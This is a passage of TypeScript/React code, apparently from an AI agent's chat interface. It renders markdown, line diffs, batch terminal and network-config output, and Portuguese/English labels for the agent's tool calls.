                    x1={x1}
                    y1={y1}
                    x2={x2}
                    y2={y2}
                    stroke="currentColor"
                    strokeOpacity="0.45"
                    strokeWidth="1.5"
                    markerEnd={`url(#${markerId})`}
                  />
                  {e.label ? (
                    <text
                      x={mx}
                      y={my}
                      textAnchor="middle"
                      fontSize="10"
                      fill="currentColor"
                      opacity="0.8"
                    >
                      {e.label.slice(0, 22)}
                    </text>
                  ) : null}
                </g>
              );
            })}
            {graph.nodes.map((n) => {
              const p = pos.get(n.id)!;
              return (
                <g key={n.id} transform={`translate(${p.x},${p.y})`}>
                  <rect
                    width={nodeW}
                    height={nodeH}
                    rx="8"
                    fill="var(--layer-2)"
                    stroke="currentColor"
                    strokeOpacity="0.35"
                    strokeWidth="1.25"
                  />
                  <text
                    x={nodeW / 2}
                    y={nodeH / 2 + 4}
                    textAnchor="middle"
                    fontSize="11.5"
                    fontWeight="600"
                    fill="currentColor"
                  >
                    {n.label.length > 22 ? n.label.slice(0, 20) + "…" : n.label}
                  </text>
                </g>
              );
            })}
          </svg>
        </div>
      ) : (
        <pre>
          <code>
            <HighlightedCode lang={lang} text={text} />
          </code>
        </pre>
      )}
    </div>
  );
}

function blocks(list: MdBlock[], deferLastCode = false): ReactNode[] {
  return list.map((b, i) => {
    const isLast = i === list.length - 1;
    switch (b.t) {
      case "h": {
        const Tag = `h${Math.min(b.level, 4)}` as "h1" | "h2" | "h3" | "h4";
        return <Tag key={i}>{inlines(b.c)}</Tag>;
      }
      case "p":
        return <p key={i}>{inlines(b.c)}</p>;
      case "list": {
        const items = b.items.map((it, j) => (
          <li key={j}>{blocks(it, deferLastCode && isLast && j === b.items.length - 1)}</li>
        ));
        return b.ordered ? (
          <ol key={i} start={b.start}>
            {items}
          </ol>
        ) : (
          <ul key={i}>{items}</ul>
        );
      }
      case "code": {
        const skipHighlight = deferLastCode && isLast;
        if (!skipHighlight && /^(mermaid|topology)$/i.test(b.lang.trim())) {
          return <MermaidDiagramBlock key={i} lang={b.lang} text={b.text} />;
        }
        return (
          <div key={i} className="md-code">
            <div className="md-code-bar">
              <span>{b.lang || "texto"}</span>
              <CopyButton text={b.text} label="Copiar" />
            </div>
            <pre>
              <code>
                {skipHighlight ? b.text : <HighlightedCode lang={b.lang} text={b.text} />}
              </code>
            </pre>
          </div>
        );
      }
      case "quote":
        return <blockquote key={i}>{blocks(b.c, deferLastCode && isLast)}</blockquote>;
      case "table":
        return (
          <div key={i} className="md-table">
            <table>
              <thead>
                <tr>
                  {b.head.map((c, k) => (
                    <th key={k} style={{ textAlign: b.align[k] ?? undefined }}>
                      {inlines(c)}
                    </th>
                  ))}
                </tr>
              </thead>
              <tbody>
                {b.rows.map((r, j) => (
                  <tr key={j}>
                    {r.map((c, k) => (
                      <td key={k} style={{ textAlign: b.align[k] ?? undefined }}>
                        {inlines(c)}
                      </td>
                    ))}
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        );
      case "hr":
        return <hr key={i} />;
    }
  });
}

const StableMarkdownChunk = memo(function StableMarkdownChunk({ text }: { text: string }) {
  const tree = useMemo(() => parseBlocksCached(text), [text]);
  return <>{blocks(tree)}</>;
});

const StableMarkdown = memo(function StableMarkdown({ text }: { text: string }) {
  const chunks = useMemo(() => splitMarkdownChunks(text), [text]);
  return (
    <>
      {chunks.map((chunk, idx) => (
        <StableMarkdownChunk key={idx} text={chunk} />
      ))}
    </>
  );
});

export function Markdown({ text, streaming, className }: { text: string; streaming: boolean; className?: string }) {
  const { stable, tail } = useMemo(
    () => (streaming ? splitStableMarkdown(text) : { stable: text, tail: "" }),
    [text, streaming],
  );
  const tailTree = useMemo(
    () => (tail ? parseBlocks(tail) : []),
    [tail],
  );
  const deferTailCode = useMemo(
    () => Boolean(streaming && tail && hasUnclosedFence(tail)),
    [streaming, tail],
  );
  return (
    <div className={"md" + (streaming ? " streaming" : "") + (className ? " " + className : "")}>
      {stable ? <StableMarkdown text={stable} /> : null}
      {tailTree.length ? blocks(tailTree, deferTailCode) : null}
    </div>
  );
}

const STATE_LABEL = { run: "executando", ok: "concluída", warn: "saiu com erro", fail: "falhou" } as const;

const SHELL_TOOLS = new Set([
  "shell",
  "bash",
  "powershell",
  "remote_shell",
  "monitor",
  "terminal_send",
  "terminal_open",
  "terminal_batch",
  "net_connect",
  "net_broadcast",
]);
const isShellTool = (name: string) => SHELL_TOOLS.has(name);
const EDIT_TOOLS = new Set(["edit_file", "write_file", "multi_edit", "apply_patch"]);
const READ_TOOLS = new Set(["read_file", "grep", "glob"]);
const BATCH_TOOLS = new Set(["terminal_batch", "net_broadcast"]);
const BURST_READ_TOOLS = new Set([
  "read_file",
  "grep",
  "glob",
  "list_dir",
  "repo_map",
  "lsp",
  "lsp_definition",
  "lsp_references",
  "lsp_hover",
  "lsp_symbols",
  "lsp_implementation",
  "lsp_rename",
  "diagnostics",
  "view_image",
]);
/// Consecutive shell/exec calls become one "Executou N comandos" row: a turn
/// that probes a device twenty times must not print twenty lines.
const BURST_COMMAND_TOOLS = new Set([
  "shell",
  "bash",
  "powershell",
  "remote_shell",
  "monitor",
  "execute_code",
  "terminal_send",
  "terminal_batch",
]);
// ponytail: teto de linhas do diff montado dos argumentos; um write_file enorme
// mostra só o começo (a caixa já rola). Subir se fizer falta.
const MAX_DIFF_ROWS = 400;
const DIFF_CTX_LINES = 3;

/** O comando de uma chamada de shell/terminal: `command`, `input` ou a lista do lote. */
function commandOf(a: Record<string, unknown> | null): string | null {
  if (!a) return null;
  for (const k of ["command", "cmd", "input"]) {
    const v = a[k];
    if (typeof v === "string" && v.trim()) return v.replace(/\n+$/, "");
  }
  if (Array.isArray(a.commands)) {
    const list = a.commands
      .map((c: unknown) =>
        typeof c === "string"
          ? c
          : c && typeof c === "object" && typeof (c as { cmd?: unknown }).cmd === "string"
            ? (c as { cmd: string }).cmd
            : "",
      )
      .filter(Boolean);
    if (list.length) return list.join("\n");
  }
  return null;
}

/** The device sessions this conversation opened: `term-1` is `acme/core`. */
const TermsContext = createContext<Terms>(new Map());

/** The device a call ran on, and its first command. */
function ShellTarget({ view, fallback }: { view: ShellView; fallback: string }) {
  const [first, ...more] = view.commands;
  const line = first?.split(/\r?\n/).map((l) => l.trim()).find(Boolean) ?? fallback;
  return (
    <>
      {view.device ? (
        <span className="tool-device" title={view.device}>
          {view.device}
        </span>
      ) : null}
      {line && line !== view.device ? (
        <span className="tool-arg cmd" title={view.commands.join("\n") || line}>
          {line}
        </span>
      ) : (
        <span className="spacer" />
      )}
      {more.length ? <span className="tool-more">+{more.length}</span> : null}
    </>
  );
}

const textLines = (s: string) => s.replace(/\n$/, "").split("\n");

/** Real line-level diff using common prefix/suffix trimming + Myers/LCS DP on the changed window. */
function computeLineDiff(oldLines: string[], newLines: string[]): DiffRow[] {
  if (oldLines.length === 0) return newLines.map((text) => ({ kind: "add", text }));
  if (newLines.length === 0) return oldLines.map((text) => ({ kind: "del", text }));

  let prefix = 0;
  const minLen = Math.min(oldLines.length, newLines.length);
  while (prefix < minLen && oldLines[prefix] === newLines[prefix]) prefix += 1;

  let suffix = 0;
  while (
    suffix < minLen - prefix &&
    oldLines[oldLines.length - 1 - suffix] === newLines[newLines.length - 1 - suffix]
  ) {
    suffix += 1;
  }

  const out: DiffRow[] = [];
  if (prefix > 0) {
    const ctxStart = Math.max(0, prefix - DIFF_CTX_LINES);
    if (ctxStart > 0) out.push({ kind: "hunk", text: `… ${ctxStart} linha(s) acima` });
    for (let i = ctxStart; i < prefix; i++) out.push({ kind: "ctx", text: oldLines[i] });
  }

  const oldMid = oldLines.slice(prefix, oldLines.length - suffix);
  const newMid = newLines.slice(prefix, newLines.length - suffix);
  const m = oldMid.length;
  const n = newMid.length;

  if (m === 0) {
    for (const text of newMid) out.push({ kind: "add", text });
  } else if (n === 0) {
    for (const text of oldMid) out.push({ kind: "del", text });
  } else if (m * n <= 40_000) {
    const cols = n + 1;
    const dp = new Int32Array((m + 1) * cols);
    for (let i = m - 1; i >= 0; i--) {
      for (let j = n - 1; j >= 0; j--) {
        if (oldMid[i] === newMid[j]) {
          dp[i * cols + j] = dp[(i + 1) * cols + (j + 1)] + 1;
        } else {
          const down = dp[(i + 1) * cols + j];
          const right = dp[i * cols + (j + 1)];
          dp[i * cols + j] = down >= right ? down : right;
        }
      }
    }
    let i = 0;
    let j = 0;
    while (i < m && j < n) {
      if (oldMid[i] === newMid[j]) {
        out.push({ kind: "ctx", text: oldMid[i] });
        i += 1;
        j += 1;
      } else if (dp[(i + 1) * cols + j] >= dp[i * cols + (j + 1)]) {
        out.push({ kind: "del", text: oldMid[i] });
        i += 1;
      } else {
        out.push({ kind: "add", text: newMid[j] });
        j += 1;
      }
    }
    while (i < m) out.push({ kind: "del", text: oldMid[i++] });
    while (j < n) out.push({ kind: "add", text: newMid[j++] });
  } else {
    for (const text of oldMid) out.push({ kind: "del", text });
    for (const text of newMid) out.push({ kind: "add", text });
  }

  if (suffix > 0) {
    const ctxEnd = Math.min(suffix, DIFF_CTX_LINES);
    const sufStart = oldLines.length - suffix;
    for (let i = 0; i < ctxEnd; i++) out.push({ kind: "ctx", text: oldLines[sufStart + i] });
    if (suffix > ctxEnd) out.push({ kind: "hunk", text: `… ${suffix - ctxEnd} linha(s) abaixo` });
  }
  return out;
}

/** Diff de uma ferramenta de edição: o unificado da prévia quando vier, senão
 * montado dos argumentos (old_string/new_string, edits, content, patch). */
function editDiff(
  name: string,
  a: Record<string, unknown> | null,
  preview?: string,
): { list: DiffRow[]; numbers: boolean; added: number; removed: number } | null {
  if (preview && /^@@ -\d+/m.test(preview)) {
    const full = diffRows(preview);
    let added = 0;
    let removed = 0;
    for (const r of full) {
      if (r.kind === "add") added += 1;
      else if (r.kind === "del") removed += 1;
    }
    return { list: full.slice(0, MAX_DIFF_ROWS), numbers: true, added, removed };
  }
  if (!a) return null;
  const out: DiffRow[] = [];
  const appendPair = (oldS: unknown, newS: unknown) => {
    const oldArr = typeof oldS === "string" && oldS ? textLines(oldS) : [];
    const newArr = typeof newS === "string" && newS ? textLines(newS) : [];
    if (oldArr.length === 0 && newArr.length === 0) return;
    out.push(...computeLineDiff(oldArr, newArr));
  };
  if (name === "edit_file") appendPair(a.old_string, a.new_string);
  else if (name === "multi_edit" && Array.isArray(a.edits)) {
    const edits = a.edits as unknown[];
    edits.forEach((e, i) => {
      if (!e || typeof e !== "object") return;
      const ed = e as Record<string, unknown>;
      if (edits.length > 1) out.push({ kind: "hunk", text: `edição ${i + 1}` });
      appendPair(ed.old_string, ed.new_string);
    });
  } else if (name === "write_file") appendPair("", a.content);
  else if (name === "apply_patch" && typeof a.patch === "string") {
    for (const t of textLines(a.patch)) {
      if (/^\*\*\* (Begin|End) Patch/.test(t)) continue;
      if (t.startsWith("***") || t.startsWith("@@")) out.push({ kind: "hunk", text: t.replace(/^\*\*\* /, "") });
      else if (t[0] === "+") out.push({ kind: "add", text: t.slice(1) });
      else if (t[0] === "-") out.push({ kind: "del", text: t.slice(1) });
      else out.push({ kind: "ctx", text: t.slice(1) });
    }
  }
  if (!out.length) return null;
  let added = 0;
  let removed = 0;
  for (const r of out) {
    if (r.kind === "add") added += 1;
    else if (r.kind === "del") removed += 1;
  }
  return { list: out.slice(0, MAX_DIFF_ROWS), numbers: false, added, removed };
}

/** Saída mono rolável (240px). A primeira linha `exit N` do shell vira etiqueta. */
function ToolOutput({
  text,
  lang,
  exitTag,
  streaming = false,
}: {
  text: string;
  lang: string;
  exitTag: boolean;
  streaming?: boolean;
}) {
  const preRef = useRef<HTMLPreElement>(null);
  const pinnedRef = useRef(true);
  const m = exitTag ? /^exit (\S+)\r?\n?/.exec(text) : null;
  const rest = m ? text.slice(m[0].length) : text;

  useEffect(() => {
    const el = preRef.current;
    if (!el) return;
    const onScroll = () => {
      pinnedRef.current = el.scrollHeight - el.scrollTop - el.clientHeight < 24;
    };
    el.addEventListener("scroll", onScroll, { passive: true });
    return () => el.removeEventListener("scroll", onScroll);
  }, []);

  useEffect(() => {
    const el = preRef.current;
    if (streaming && pinnedRef.current && el) {
      el.scrollTop = el.scrollHeight;
    }
  }, [rest, streaming]);

  return (
    <div className="tool-out-wrap">
      {m ? <span className={"tool-exit " + (m[1] === "0" ? "ok" : "warn")}>exit {m[1]}</span> : null}
      {rest.trim() ? (
        <pre ref={preRef} className="tool-out">
          <HighlightedCode lang={lang} text={rest} />
        </pre>
      ) : null}
    </div>
  );
}

function stripCodeFence(raw: string): string {
  const lines = raw.replace(/\r\n/g, "\n").trim().split("\n");
  if (lines.length > 0 && /^```[a-zA-Z0-9_-]*\s*$/.test(lines[0].trim())) {
    lines.shift();
    if (lines.length > 0 && lines[lines.length - 1].trim() === "```") {
      lines.pop();
    }
  }
  return lines.join("\n").trim();
}

interface BatchSection {
  title: string;
  body: string;
  durationMs: string | null;
  isErr: boolean;
}

function parseBatchSections(raw: string): { preamble: string; sections: BatchSection[] } | null {
  const firstHeading = /^### /m.exec(raw);
  if (!firstHeading) return null;
  const preamble = raw.slice(0, firstHeading.index).trim();
  const rest = raw.slice(firstHeading.index);
  const parts = rest.split(/^### /m).filter((p) => p.length > 0);
  if (!parts.length) return null;

  const sections: BatchSection[] = parts.map((part) => {
    const nl = part.indexOf("\n");
    const rawHeader = (nl >= 0 ? part.slice(0, nl) : part).trim();
    const rawBody = nl >= 0 ? part.slice(nl + 1) : "";
    const body = stripCodeFence(rawBody);

    let title = rawHeader;
    let durationMs: string | null = null;
    let headerErr = false;

    // Parse `(host · 42 ms)` or `(42ms)` or `(host · ERRO)`
    const parenMatch = /^(.*?)\s*\(([^)]+)\)\s*$/.exec(rawHeader);
    if (parenMatch) {
      const base = parenMatch[1].trim();
      const segs = parenMatch[2].split(/\s*·\s*/).map((s) => s.trim()).filter(Boolean);
      const kept: string[] = [];
      for (const seg of segs) {
        const msMatch = /^(\d+\s*ms)$/i.exec(seg);
        if (msMatch) {
          durationMs = msMatch[1].replace(/\s+/g, "");
        } else if (/^(erro|error|fail|failed)$/i.test(seg)) {
          headerErr = true;
        } else {
          kept.push(seg);
        }
      }
      title = kept.length ? `${base} (${kept.join(" · ")})` : base;
    } else {
      const trailingMs = /^(.*?)\s+(\d+\s*ms)\s*$/i.exec(rawHeader);
      if (trailingMs) {
        title = trailingMs[1].trim();
        durationMs = trailingMs[2].replace(/\s+/g, "");
      }
    }

    const bodyErr =
      /^\[(?:não enviado|cancelado|sessão encerrou|lote interrompido)/im.test(body) ||
      /^(?:erro:|% Invalid|Error:|syntax error|timed out|failed)/im.test(body);

    return {
      title: title || rawHeader,
      body,
      durationMs,
      isErr: headerErr || bodyErr,
    };
  });

  return { preamble, sections };
}

function BatchSectionRow({ section, defaultOpen }: { section: BatchSection; defaultOpen: boolean }) {
  const lang = useLang();
  const [open, setOpen] = useState(defaultOpen);
  return (
    <div className={"tool-batch-item" + (open ? " open" : "") + (section.isErr ? " err" : "")}>
      <div className="tool-batch-head-row">
        <button
          type="button"
          className="tool-batch-head"
          aria-expanded={open}
          onClick={() => setOpen((v) => !v)}
        >
          <ChevronRight size={13} strokeWidth={2} className="chev" />
          <span
            className={"tool-batch-status " + (section.isErr ? "err" : "ok")}
            aria-label={section.isErr ? tr(lang, "Erro", "Error") : tr(lang, "OK", "OK")}
          >
            {section.isErr ? <X size={13} strokeWidth={2.25} /> : <Check size={13} strokeWidth={2.25} />}
          </span>
          <span className="tool-batch-title" title={section.title}>
            {section.title}
          </span>
          {section.durationMs ? <span className="tool-batch-ms">{section.durationMs}</span> : null}
        </button>
        {section.body ? <CopyButton text={section.body} /> : null}
      </div>
      {open ? (
        <div className="tool-batch-body">
          {section.body ? (
            <pre className="tool-out">
              <HighlightedCode lang="net" text={section.body} />
            </pre>
          ) : (
            <span className="tool-batch-preamble">{tr(lang, "(sem saída)", "(no output)")}</span>
          )}
        </div>
      ) : null}
    </div>
  );
}

function NetDiffBody({ out, streaming }: { out: string; streaming: boolean }) {
  const lang = useLang();
  const parsed = useMemo(() => {
    const rbMarker = /^###\s+Rollback[^\n]*$/im.exec(out);
    const diffPart = (rbMarker ? out.slice(0, rbMarker.index) : out).trim();
    const rollbackRaw = rbMarker ? out.slice(rbMarker.index + rbMarker[0].length) : "";
    const rollback = rollbackRaw ? stripCodeFence(rollbackRaw) : "";

    const rowsList: DiffRow[] = [];
    let summary: string | null = null;
    for (const line of diffPart.replace(/\r\n/g, "\n").split("\n")) {
      if (!line.trim()) continue;
      if (/^##\s+/.test(line)) {
        summary = line.replace(/^##\s+/, "").trim();
      } else if (/^\[[+\-~]\s+bloco/i.test(line)) {
        rowsList.push({ kind: "hunk", text: line });
      } else if (/^\s{0,2}\+\s/.test(line)) {
        rowsList.push({ kind: "add", text: line.replace(/^\s{0,2}\+\s/, "") });
      } else if (/^\s{0,2}-\s/.test(line)) {
        rowsList.push({ kind: "del", text: line.replace(/^\s{0,2}-\s/, "") });
      } else {
        rowsList.push({ kind: "ctx", text: line });
      }
    }
    const hasChanges = rowsList.some((r) => r.kind === "add" || r.kind === "del");
    return { summary, rowsList, hasChanges, rollback };
  }, [out]);

  return (
    <>
      {parsed.summary ? <p className="tool-batch-preamble">{parsed.summary}</p> : null}
      {parsed.hasChanges ? (
        <div className="tool-diff">
          <DiffLines list={parsed.rowsList.slice(0, MAX_DIFF_ROWS)} numbers={false} />
        </div>
      ) : (
        <ToolOutput text={out} lang="net" exitTag={false} streaming={streaming} />
      )}
      {parsed.rollback ? (
        <div className="tool-rollback">
          <div className="tool-rollback-head">
            <span className="tool-rollback-title">
              {tr(lang, "Rollback sugerido", "Suggested rollback")}
            </span>
            <CopyButton text={parsed.rollback} label={tr(lang, "Copiar rollback", "Copy rollback")} />
          </div>
          <pre className="tool-out">
            <HighlightedCode lang="net" text={parsed.rollback} />
          </pre>
        </div>
      ) : null}
    </>
  );
}

/** Corpo aberto de uma ferramenta, conforme o tipo: comando + saída, diff,
 * arquivo realçado pela extensão, Python execute_code, lote ou JSON. */
function ToolBody(props: {
  row: ToolRow;
  argsObj: Record<string, unknown> | null;
  parsed: unknown;
  path: string | null;
  out: string | undefined;
}) {
  const lang = useLang();
  const { row, argsObj, out } = props;
  const streaming = row.ok === undefined;

  if (row.name === "execute_code") {
    const code = typeof argsObj?.code === "string" ? argsObj.code : "";
    const copyVal = out ?? code;
    return (
      <div className="tool-detail">
        {code ? (
          <pre className="tool-out">
            <HighlightedCode lang="py" text={code} />
          </pre>
        ) : null}
        {out ? <ToolOutput text={out} lang="" exitTag streaming={streaming} /> : null}
        {copyVal ? (
          <div className="tool-detail-actions">
            {code && out ? <CopyButton text={code} label={tr(lang, "Copiar código", "Copy code")} /> : null}
            <CopyButton text={copyVal} label={tr(lang, "Copiar", "Copy")} />
          </div>
        ) : null}
      </div>
    );
  }

  // A tool that attached a picture for the model (view_image, a desktop or
  // browser screenshot) says so with a `![imagem](<path>)` line: show it here,
  // where it was taken, not as a message of the person.
  const shot = out ? TOOL_IMG.exec(out)?.[1] : undefined;
  const imagePath = row.name === "view_image" && props.path ? props.path : shot;
  if (imagePath) {
    const fileBase = imagePath.split(/[\\/]/).pop() ?? imagePath;
    return (
      <div className="tool-detail">
        <div className="tool-image-preview">
          <MdImage src={imagePath} alt={fileBase} />
        </div>
        {out ? <ToolOutput text={out} lang="" exitTag={false} streaming={streaming} /> : null}
        <div className="tool-detail-actions">
          <CopyButton text={out ?? imagePath} label={tr(lang, "Copiar", "Copy")} />
        </div>
      </div>
    );
  }

  if (row.name === "net_diff") {
    const copyVal = out ?? (props.parsed ? JSON.stringify(props.parsed, null, 2) : row.args);
    return (
      <div className="tool-detail">
        {out ? (
          <NetDiffBody out={out} streaming={streaming} />
        ) : props.parsed ? (
          <pre className="tool-out tool-args">
            <HighlightedCode lang="json" text={JSON.stringify(props.parsed, null, 2)} />
          </pre>
        ) : null}
        {copyVal ? (
          <div className="tool-detail-actions">
            <CopyButton text={copyVal} label={tr(lang, "Copiar", "Copy")} />
          </div>
        ) : null}
      </div>
    );
  }

  if (BATCH_TOOLS.has(row.name)) {
    const cmd = commandOf(argsObj);
    const batch = out ? parseBatchSections(out) : null;
    if (batch) {
      return (
        <div className="tool-detail">
          {cmd ? (
            <div className="tool-cmd">
              <span className="tool-prompt" aria-hidden>
                $
              </span>
              <code>
                <HighlightedCode lang="net" text={cmd} />
              </code>
            </div>
          ) : null}
          {batch.preamble ? <p className="tool-batch-preamble">{batch.preamble}</p> : null}
          <div className="tool-batch-list">
            {batch.sections.map((s, idx) => (
              <BatchSectionRow key={`${idx}-${s.title}`} section={s} defaultOpen={s.isErr || batch.sections.length <= 1} />
            ))}
          </div>
          <div className="tool-detail-actions">
            <CopyButton text={out ?? cmd ?? row.args} label={tr(lang, "Copiar", "Copy")} />
          </div>
        </div>
      );
    }
  }

  if (isShellTool(row.name)) {
    const cmd = commandOf(argsObj);
    const codeLang = /^(net_|terminal_)/.test(row.name) ? "net" : "sh";
    const copyVal = out ?? cmd ?? row.args;
    return (
      <div className="tool-detail">
        {cmd ? (
          <div className="tool-cmd">
            <span className="tool-prompt" aria-hidden>
              $
            </span>
            <code>
              <HighlightedCode lang={codeLang} text={cmd} />
            </code>
          </div>
        ) : null}
        {out ? <ToolOutput text={out} lang={codeLang === "net" ? "net" : ""} exitTag streaming={streaming} /> : null}
        {copyVal ? (
          <div className="tool-detail-actions">
            {cmd && out ? <CopyButton text={cmd} label={tr(lang, "Copiar comando", "Copy command")} /> : null}
            <CopyButton text={copyVal} label={tr(lang, "Copiar", "Copy")} />
          </div>
        ) : null}
      </div>
    );
  }

  if (EDIT_TOOLS.has(row.name)) {
    const diff = editDiff(row.name, argsObj, row.preview);
    const copyVal = out ?? (typeof argsObj?.new_string === "string" ? argsObj.new_string : row.args);
    return (
      <div className="tool-detail">
        {diff ? (
          <div className="tool-diff">
            <DiffLines list={diff.list} numbers={diff.numbers} />
          </div>
        ) : null}
        {out && !diff?.numbers ? <ToolOutput text={out} lang="" exitTag={false} streaming={streaming} /> : null}
        {copyVal ? (
          <div className="tool-detail-actions">
            <CopyButton text={copyVal} label={tr(lang, "Copiar", "Copy")} />
          </div>
        ) : null}
      </div>
    );
  }

  if (READ_TOOLS.has(row.name) || row.name === "lsp" || row.name.startsWith("lsp_")) {
    const base = props.path?.split(/[\\/]/).pop() ?? "";
    const ext = base.includes(".") ? (base.split(".").pop() ?? "") : "";
    const searchTerm =
      typeof argsObj?.pattern === "string"
        ? argsObj.pattern
        : typeof argsObj?.query === "string"
          ? argsObj.query
          : typeof argsObj?.symbol === "string"
            ? argsObj.symbol
            : null;
    const copyVal = out ?? (props.parsed ? JSON.stringify(props.parsed, null, 2) : row.args);
    return (
      <div className="tool-detail">
        {searchTerm || (row.name !== "read_file" && props.path) ? (
          <div className="tool-subhead">
            {searchTerm ? (
              <span>
                <span className="tool-subhead-key">{tr(lang, "busca:", "query:")} </span>
                <span className="tool-subhead-val">{searchTerm}</span>
              </span>
            ) : null}
            {row.name !== "read_file" && props.path ? (
              <span>
                <span className="tool-subhead-key">{tr(lang, "em:", "in:")} </span>
                <span className="tool-subhead-val">{props.path}</span>
              </span>
            ) : null}
          </div>
        ) : null}
        {out ? <ToolOutput text={out} lang={ext} exitTag={false} streaming={streaming} /> : null}
        {copyVal ? (
          <div className="tool-detail-actions">
            <CopyButton text={copyVal} label={tr(lang, "Copiar", "Copy")} />
          </div>
        ) : null}
      </div>
    );
  }

  const hasArgs =
    props.parsed !== null && typeof props.parsed === "object" && Object.keys(props.parsed).length > 0;
  const outJson = out ? /^\s*[[{]/.test(out) && parseArgs(out) !== null : false;
  const outLang = outJson ? "json" : row.name.startsWith("net_") ? "net" : "";
  const copyVal = out ?? (hasArgs ? JSON.stringify(props.parsed, null, 2) : row.args);
  return (
    <div className="tool-detail">
      {hasArgs ? (
        <pre className="tool-out tool-args">
          <HighlightedCode lang="json" text={JSON.stringify(props.parsed, null, 2)} />
        </pre>
      ) : !out && row.args ? (
        <pre className="tool-out tool-args">{row.args}</pre>
      ) : null}
      {out ? <ToolOutput text={out} lang={outLang} exitTag={false} streaming={streaming} /> : null}
      {copyVal ? (
        <div className="tool-detail-actions">
          <CopyButton text={copyVal} label={tr(lang, "Copiar", "Copy")} />
        </div>
      ) : null}
    </div>
  );
}

const FILE_TOOLS = new Set([
  "read_file",
  "edit_file",
  "multi_edit",
  "write_file",
  "apply_patch",
  "view_image",
  "diagnostics",
  "lsp",
  "lsp_definition",
  "lsp_references",
  "lsp_hover",
  "lsp_symbols",
  "lsp_implementation",
  "lsp_rename",
]);

function toolActionLabel(name: string, lang: Lang): string {
  switch (name) {
    case "read_file":
    case "diagnostics":
    case "lsp":
    case "lsp_definition":
    case "lsp_references":
    case "lsp_hover":
    case "lsp_symbols":
    case "lsp_implementation":
    case "lsp_rename":
      return tr(lang, "Analisou", "Analyzed");
    case "view_image":
      return tr(lang, "Visualizou", "Viewed");
    case "edit_file":
    case "multi_edit":
    case "apply_patch":
      return tr(lang, "Editou", "Edited");
    case "write_file":
      return tr(lang, "Criou", "Created");
    case "grep":
    case "glob":
    case "repo_map":
    case "web_search":
    case "skill_search":
    case "session_search":
      return tr(lang, "Buscou", "Searched");
    case "web_fetch":
      return tr(lang, "Buscou URL", "Fetched");
    case "list_dir":
      return tr(lang, "Listou", "Listed");
    case "shell":
    case "bash":
    case "powershell":
    case "remote_shell":
    case "monitor":
      return tr(lang, "Executou", "Ran");
    case "execute_code":
      return tr(lang, "Executou código", "Executed code");
    case "net_connect":
      return tr(lang, "Conectou", "Connected");
    case "terminal_batch":
    case "net_broadcast":
      return tr(lang, "Executou em lote", "Batch ran");
    case "terminal_open":
      return tr(lang, "Abriu terminal", "Opened terminal");
    case "terminal_send":
      return tr(lang, "Enviou comando", "Sent command");
    case "net_inventory":
      return tr(lang, "Inventário", "Inventory");
    case "net_probe":
      return tr(lang, "Sondagem", "Probed");
    case "net_path":
      return tr(lang, "Rota", "Traced");
    case "net_vpn":
      return tr(lang, "VPN", "VPN");
    case "net_transfer":
      return tr(lang, "Transferiu", "Transferred");
    case "remote_project":
      return tr(lang, "Projeto no servidor", "Server project");
    case "net_change":
      return tr(lang, "Mudou com retorno", "Guarded change");
    case "net_audit":
      return tr(lang, "Topologia e auditoria", "Topology and audit");
    case "net_backup":
      return tr(lang, "Backup", "Backed up");
    case "net_diff":
      return tr(lang, "Comparou config", "Config diff");
    case "net_snmp":
      return tr(lang, "Consultar SNMP", "SNMP query");
    case "net_api":
      return tr(lang, "API de rede", "Network API");
    case "net_zabbix":
      return tr(lang, "Consultar Zabbix", "Zabbix query");
    case "agent":
      return tr(lang, "Delegou", "Delegated");
    case "agent_manage":
      return tr(lang, "Agente", "Agent");
    case "skill":
    case "skill_load":
      return tr(lang, "Carregou skill", "Loaded skill");
    case "memory":
    case "memory_save":
    case "memory_update":
    case "memory_forget":
    case "memory_recall":
      return tr(lang, "Memória", "Memory");
    case "process":
      return tr(lang, "Processo", "Process");
    case "sleep":
      return tr(lang, "Aguardou", "Waited");
    case "task_plan":
      return tr(lang, "Planejou etapas", "Updated steps");
    case "task_create":
    case "task_update":
    case "task_get":
      return tr(lang, "Tarefa", "Task");
    case "task_list":
      return tr(lang, "Tarefas", "Tasks");
    default:
      return name;
  }
}

function toolSubAction(name: string, a: Record<string, unknown> | null, lang: Lang): string | null {
  const act = typeof a?.action === "string" ? a.action.toLowerCase() : typeof a?.op === "string" ? a.op.toLowerCase() : "";
  if (name === "memory" || name.startsWith("memory_")) {
    const k = act || name.replace(/^memory_/, "");
    if (k === "save" || k === "add") return tr(lang, "salvar", "save");
    if (k === "search" || k === "recall" || k === "query") return tr(lang, "buscar", "search");
    if (k === "forget" || k === "delete" || k === "remove") return tr(lang, "esquecer", "forget");
    if (k === "list") return tr(lang, "listar", "list");
    if (k === "update") return tr(lang, "atualizar", "update");
    return k || null;
  }
  if (name === "lsp" || name.startsWith("lsp_")) {
    const k = act || name.replace(/^lsp_/, "");
    if (k === "definition") return tr(lang, "definição", "definition");
    if (k === "references") return tr(lang, "referências", "references");
    if (k === "symbols" || k === "document_symbols" || k === "workspace_symbols") return tr(lang, "símbolos", "symbols");
    if (k === "hover") return tr(lang, "hover", "hover");
    if (k === "implementation") return tr(lang, "implementação", "implementation");
    if (k === "rename") return tr(lang, "renomear", "rename");
    return k || null;
  }
  if (name === "process") {
    if (act === "list") return tr(lang, "listar", "list");
    if (act === "output" || act === "read" || act === "log" || act === "poll") return tr(lang, "saída", "output");
    if (act === "kill" || act === "stop" || act === "terminate") return tr(lang, "encerrar", "kill");
    return act || null;
  }
  if (name === "agent_manage") {
    if (act === "list") return tr(lang, "listar", "list");
    if (act === "create") return tr(lang, "criar", "create");
    if (act === "update") return tr(lang, "atualizar", "update");
    if (act === "delete" || act === "remove") return tr(lang, "remover", "delete");
    if (act === "get") return tr(lang, "detalhes", "get");
    return act || null;
  }
  if (name === "net_inventory") {
    if (act === "list") return tr(lang, "listar", "list");
    if (act === "get") return tr(lang, "detalhes", "get");
    if (act === "add" || act === "create") return tr(lang, "adicionar", "add");
    if (act === "update") return tr(lang, "atualizar", "update");
    if (act === "remove" || act === "delete") return tr(lang, "remover", "remove");
    if (act === "discover" || act === "scan") return tr(lang, "descobrir", "discover");
    return act || null;
  }
  if (name === "net_vpn") {
    if (act === "status") return tr(lang, "status", "status");
    if (act === "up" || act === "connect") return tr(lang, "conectar", "up");
    if (act === "down" || act === "disconnect") return tr(lang, "desconectar", "down");
    if (act === "list" || act === "peers" || act === "tunnels") return tr(lang, "listar", "list");
    return act || null;
  }
  if (name === "net_snmp") {
    const preset = typeof a?.preset === "string" && a.preset.trim() ? a.preset.trim() : "";
    return preset || act || null;
  }
  if (name === "net_api") {
